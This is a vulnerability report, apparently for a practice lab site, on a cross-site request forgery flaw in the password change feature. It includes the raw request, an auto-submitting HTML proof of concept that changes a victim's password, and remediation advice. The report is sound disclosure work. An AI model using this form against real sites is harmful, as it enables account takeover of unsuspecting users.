## CSRF Password Change - Unprotected Account Settings

## Description

**Affected URL:** https://security.pwnedbox.site/

The account password update functionality is vulnerable to Cross-Site Request Forgery (CSRF) due to insufficient request validation. An attacker can trick an authenticated user into submitting a password change request through a malicious HTML page, allowing the attacker to set a password of their choice without the victim's explicit consent.

## Steps to Reproduce

1. Log in to the victim's account and navigate to Account Settings.
2. Intercept the password change request using Burp Suite.
3. Generate a CSRF PoC containing the `new_password` and `confirm_password` parameters.
4. Open the generated HTML page in the victim's authenticated browser.
5. Verify that the password change request is automatically submitted.
6. Confirm that the application displays a successful password update message.

## POC (Proof of Concept)

**Lab Address:** https://security.pwnedbox.site/

**Affected Endpoint:** `/index.php?action=settings`

**HTTP Method:** POST

**Vulnerable Parameters:** `new_password`, `confirm_password`

**Request:**

```http
POST /index.php?action=settings HTTP/2
Host: security.pwnedbox.site
Content-Type: application/x-www-form-urlencoded
Cookie: PULSE_SESSID=<victim-session>

new_password=qwerty&confirm_password=qwerty
```

**CSRF PoC HTML:**

```html
<html>
<body>
<form action="https://security.pwnedbox.site/index.php?action=settings"
      method="POST">
    <input type="hidden" name="new_password" value="qwerty">
    <input type="hidden" name="confirm_password" value="qwerty">
    <input type="submit" value="Submit Request">
</form>
<script>
    document.forms[0].submit();
</script>
</body>
</html>
```

**Burp Suite PoC Reference Link:**

http://burpsuite/show/1/i7geb0tbrt4wreicehg8bzcom11v4o2g

**Observed Result:**

- The CSRF PoC page automatically submitted the password change request.
- The victim's account password was successfully changed to `qwerty`.
- The application displayed the confirmation message: **"Your password has been updated successfully."**

**Screenshot:**

<img width="1920" height="1200" alt="image" src="https://github.com/user-attachments/assets/30dafd66-9030-4b57-a795-f77eb8d85b1f" />

<img width="1920" height="1200" alt="image" src="https://github.com/user-attachments/assets/ccefd6d0-fdac-4e07-adde-01db28ac9dae" />

<img width="1920" height="1200" alt="image" src="https://github.com/user-attachments/assets/fcb676ad-0bad-44af-a5be-cc8b48a43591" />

<img width="1920" height="1200" alt="image" src="https://github.com/user-attachments/assets/0bec556b-8a36-4b21-9898-4b2f4d327711" />

## Impact

- An attacker can trigger an unauthorized password change on a victim's account.
- The attacker may gain control of the victim's account by setting a password known to them.
- The victim may lose access to their account after the password is changed.
- Unauthorized account access may expose sensitive information and account functionality.

## Remediation

1. Implement unpredictable anti-CSRF tokens and validate them on every password change request.
2. Require the user's current password before processing password changes.
3. Validate the `Origin` header and, where appropriate, the `Referer` header as additional protection.
4. Configure session cookies with the `SameSite` attribute, preferably `Lax` or `Strict` where compatible.
5. Send a notification to the user's registered email address whenever the account password is changed.
